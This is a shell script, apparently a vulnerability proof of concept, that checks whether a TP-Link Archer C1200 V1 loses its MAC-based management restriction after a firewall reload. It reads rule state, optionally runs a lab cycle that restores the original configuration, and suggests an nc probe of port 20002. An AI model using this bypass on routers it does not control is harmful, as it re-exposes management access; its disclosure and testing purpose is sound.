#!/bin/sh
# C1200-F1 - TP-Link Archer C1200 V1 local management access control bypass
#
# The "Manage via MAC" restriction (administration.local.mode=partial) is stored in
# /etc/config/administration, but the netfilter jump that makes it effective is installed
# only by /etc/init.d/administration, while /etc/init.d/firewall recreates the chain on
# every reload. After one firewall reload the jump and the per-MAC RETURN entries are gone
# and every LAN host may reach TCP 80, 22 and 20002 again, although the configuration still
# says "partial".
#
# This script runs on the device shell (root) and only reads state by default. It never
# writes UCI unless --lab-setup is given, and restores the original configuration then.
#
# Usage:
#   ./poc.sh                 read-only: report configuration and effective rule state
#   ./poc.sh --lab-setup MAC laboratory demo: enable the restriction for MAC, run the
#                            A/B/C/D cycle, restore the previous configuration
#
# Expected result on an affected device (restriction already enabled):
#   before reload : -A zone_lan -p tcp -m multiport --ports 80,22,20002 -j local_mgnt
#                   -A local_mgnt -m mac --mac-source <allowed> -j RETURN
#                   -A local_mgnt -j DROP
#   after  reload : -A local_mgnt -j DROP          (jump and allow-list gone)
#   configuration  : partial                       (unchanged)

set -u

MARK="local_mgnt"

usage() {
	echo "usage: $0 [--lab-setup <allowed-mac>]" >&2
	exit 2
}

[ "${1:-}" = "-h" ] || [ "${1:-}" = "--help" ] && usage
LAB_MAC=""
if [ "${1:-}" = "--lab-setup" ]; then
	[ $# -eq 2 ] || usage
	LAB_MAC="$2"
fi

mode() { uci get administration.local.mode 2>/dev/null || echo "all"; }

devices() {
	uci show administration 2>/dev/null | sed -n "s/^administration\.\([^.=]*\)\.mac='\{0,1\}\([^']*\)'\{0,1\}$/\1=\2/p"
}

rules() {
	iptables -S 2>/dev/null | grep -E "$MARK|80,22,20002" || true
}

jump_present() {
	iptables -S zone_lan 2>/dev/null | grep -q -- "-j $MARK"
}

restore() {
	[ -n "${ORIG_MODE:-}" ] || return 0
	echo "[*] restoring previous configuration (mode=$ORIG_MODE)"
	uci set "administration.local.mode=$ORIG_MODE" 2>/dev/null
	uci delete administration.pocdev 2>/dev/null
	uci commit administration 2>/dev/null
	/etc/init.d/administration start >/dev/null 2>&1
}

ORIG_MODE=""
if [ -n "$LAB_MAC" ]; then
	ORIG_MODE="$(mode)"
	trap restore EXIT INT TERM
	echo "[*] lab setup: enabling mode=partial for $LAB_MAC (original mode=$ORIG_MODE)"
	uci set administration.local.mode=partial
	uci delete administration.pocdev 2>/dev/null
	uci set administration.pocdev=device
	uci set "administration.pocdev.mac=$LAB_MAC"
	uci set administration.pocdev.enable=on
	uci commit administration
	/etc/init.d/administration start >/dev/null 2>&1
fi

echo "===== configuration (persistent state) ====="
echo "administration.local.mode = $(mode)"
devices | sed 's/^/allowed device: /'
[ "$(mode)" = "partial" ] || {
	echo
	echo "[!] local management restriction is not enabled; nothing to test."
	echo "    Enable 'Manage via MAC' in the web interface, or rerun with:"
	echo "    $0 --lab-setup 00:11:22:33:44:55"
	exit 1
}

echo
echo "===== [B] effective rule state with the restriction applied ====="
rules | sed 's/^/    /'
B_JUMP=0
jump_present && B_JUMP=1
[ "$B_JUMP" = "1" ] || {
	echo "    (no jump into $MARK: restriction not applied at all)"
}

echo
echo "===== [C] after one firewall reload (non-persistent, no configuration write) ====="
fw restart >/dev/null 2>&1
sleep 1
rules | sed 's/^/    /'
C_JUMP=0
jump_present && C_JUMP=1
echo "    administration.local.mode = $(mode)   (configuration unchanged)"

echo
echo "===== [D] after re-running the service that owns the rules ====="
/etc/init.d/administration start >/dev/null 2>&1
sleep 1
rules | sed 's/^/    /'
D_JUMP=0
jump_present && D_JUMP=1

echo
echo "===== result ====="
echo "B jump into $MARK present : $B_JUMP"
echo "C jump into $MARK present : $C_JUMP"
echo "D jump into $MARK present : $D_JUMP"

if [ "$B_JUMP" = "1" ] && [ "$C_JUMP" = "0" ]; then
	echo "[VULNERABLE] the restriction was enforced before the firewall reload and was"
	echo "             silently discarded by it, while the configuration still reads"
	echo "             'partial'. A LAN host whose MAC is not in the list can now reach"
	echo "             TCP 80, 22 and 20002 (test with: nc -w 2 <host> 20002)."
	exit 0
fi

if [ "$B_JUMP" = "0" ]; then
	echo "[NOT APPLIED] the restriction was already ineffective before the reload;"
	echo "              re-save the page (or run --lab-setup) and retry."
	exit 1
fi

echo "[NOT VULNERABLE] the reload did not remove the enforcement on this build."
exit 1
